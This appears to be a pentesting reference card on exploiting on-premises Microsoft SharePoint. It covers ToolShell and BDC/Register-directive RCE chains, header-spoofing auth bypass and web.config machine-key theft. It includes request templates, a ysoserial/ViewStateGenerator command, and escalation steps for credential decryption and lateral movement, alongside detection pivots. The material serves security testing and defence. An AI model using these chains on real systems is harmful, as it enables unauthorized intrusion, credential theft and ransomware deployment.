# Microsoft SharePoint (ToolShell & BDC/Register RCE)

`network-services-pentesting/pentesting-web/microsoft-sharepoint.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/microsoft-sharepoint.md)

> On-prem SharePoint on ASP.NET/IIS exposes the full ViewState/web.config attack surface plus proprietary ASPX pages and web services; the 2025 ToolShell chain and 2026 BDC/Register-directive flaws give unauthenticated ViewState-deserialization RCE, auth bypass, and web.config/machineKey disclosure.

## Fire when you see (fingerprints)
- Paths /_layouts/15/ (e.g. SharePointHome.png, init.js with spPageContextInfo), /_vti_bin/client.svc (WCF/XSI), /_vti_bin/Lists.asmx, /_catalogs/masterpage/
- /_layouts/15/ToolPane.aspx present (ToolShell target)
- ASP.NET artifacts: __VIEWSTATE, __REQUESTDIGEST / X-RequestDigest, ASPXAUTH cookie, w3wp.exe
- /_api/web/... and /_vti_bin/client.svc/ProcessQuery OData/CSOM endpoints
- BusinessDataMetadataCatalog folder and .bdcm uploads


## Detection
- Favicon/keyword enum: curl /_layouts/15/images/SharePointHome.png ; curl /_vti_bin/client.svc | file -
- Version leak: curl /_layouts/15/init.js | grep spPageContextInfo
- Enumerate sites/site-collections (needs >= Anonymous) with SharePointURLBrute.py
- Probe /_layouts/15/ToolPane.aspx reachability; test X-Forms_BaseUrl / Referer header spoofing for the auth bypass


## Exploitation
- CVE-2025-49704 code injection on ToolPane.aspx: ?PageView=...&DefaultWebPartId=<payload> injects server-side-include C# compiled by ASP.NET (Process.Start)
- CVE-2025-49706 auth bypass: ToolPane.aspx trusts X-Forms_BaseUrl header; point it to /_layouts/15/ to bypass root-site MFA/SSO unauthenticated
- CVE-2025-53770 unauth ViewState deserialization -> RCE: POST unsigned/MAC-only __VIEWSTATE triggering .NET deserialization inside w3wp.exe
- CVE-2025-53771 path traversal: Source=../../../../web.config returns the file leaking <machineKey validationKey/decryptionKey> and connection strings
- If signing enabled, steal ValidationKey/DecryptionKey from any web.config and forge payload with ysoserial.net/ViewStateGenerator
- ToolShell full chain (Ink Dragon): POST /_layouts/15/ToolPane.aspx with Referer: https://<victim>/_layouts/15/ + fake X-Forms_BaseUrl + serialized ysoserial gadget in body — runs in w3wp.exe without touching disk
- BDC model RCE (CVE-2026-63520): .bdcm with assembly-qualified TypeName (>=15 chars) reaches Type.GetType; recursive descriptor construction + reflected property setters invoke ObjectDataProvider/Process.Start or LosFormatter.Deserialize; trigger via CSOM FindSpecificDefault -> CreateDefaultParameterInstancesInternal -> DotNetTypeReflector.Instantiate
- Register-directive parser desync (CVE-2026-65660): quote-injection splits a second Register directive across Register blob and tag blob (ignoreParentFrozen=' open attribute) so VerifyControlOnSafeList/ValidateTypeNames check differs from final designer parser input -> unsafe type registration -> ExpandedWrapper+ObjectDataProvider -> XamlServices.Parse of LosFormatter ActivitySurrogateSelector graph


## Escalation
- Read/rotate machine keys via planted ASPX shell -> forge ViewState and ASPXAUTH cookies across the whole farm
- aspnet_regiis.exe -px "connectionStrings"/"appSettings" to decrypt RsaProtectedConfigurationProvider sections -> SQL/SMTP/service creds
- Reuse IIS APPPOOL\SharePoint domain account (often local admin) over SMB/RDP/WinRM to sibling farm servers (psexec, sc create, scheduled tasks)
- Reuse leaked <machineKey> internally for lateral ViewState exploitation between trusting internal zones even after perimeter patch
- Post-RCE: AK47C2 DNS/HTTP backdoor, X2ANYLOCK/LockBit ransomware via 7z.exe DLL side-loading; persistence via SYSCHECK scheduled task and masqueraded services; permissive Defender-named outbound firewall rule


## Bypasses
- Auth bypass via X-Forms_BaseUrl + Referer header spoofing makes ToolPane.aspx look like a trusted-layout request and skips front-door auth
- Register-directive SafeControls/type-check bypass by reassembling text that was validated separately (ignoreParentFrozen ignored by designer ProcessAttributes)
- Pre-auth reachability of parser via anonymously reachable WebPartPage: POST through /_layouts/15/AddGallery.aspx?DisplayMode=Edit&a=/ToolPane.aspx reaches ToolPaneCreationAndInitialization before EnsureAuthentication (only on builds lacking June 2026 fix)
- Sites that copied a sample validationKey from documentation are forgeable even if fully patched


## Payloads
```
/_layouts/15/ToolPane.aspx?PageView=...&DefaultWebPartId=<C# SSI payload>
X-Forms_BaseUrl: /_layouts/15/ (with Referer: https://<victim>/_layouts/15/)
ToolPane.aspx Source=../../../../web.config
ysoserial.exe -g TypeConfuseDelegate -f Json.Net -o raw -c "cmd /c whoami" | ViewStateGenerator.exe --validation-key <hex> --decryption-key <hex>
CSOM: POST /_vti_bin/client.svc/ProcessQuery with <Method Name="FindSpecificDefault" .../> after .bdcm upload to BusinessDataMetadataCatalog
```


## Tools
- ysoserial.net / ysodom (ObjectDataProvider, TypeConfuseDelegate, ActivitySurrogateSelector gadgets)
- ViewStateGenerator.exe
- SharePointURLBrute.py (Office365-ADFSBrute)
- aspnet_regiis.exe


## Notes
- ToolShell does NOT require a file write; prefer validated analyses (CISA, Securelist, Eye Security) over speculative GitHub PoCs
- BDC/Register chains normally need a low-priv authenticated account + valid X-RequestDigest unless combined with an independent auth bypass; the durable issue is unsafe type selection/materialization, not one specific gadget
- Detection pivots: BusinessDataMetadataCatalog creation + .bdcm upload via Files/add, ProcessQuery bodies with FindSpecificDefault, assembly-qualified TypeName referencing ObjectDataProvider/Process/ProcessStartInfo/LosFormatter, unusual child processes of w3wp.exe


## Related
- exploiting-__viewstate-parameter.md
- basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md
- iis-internet-information-services.md

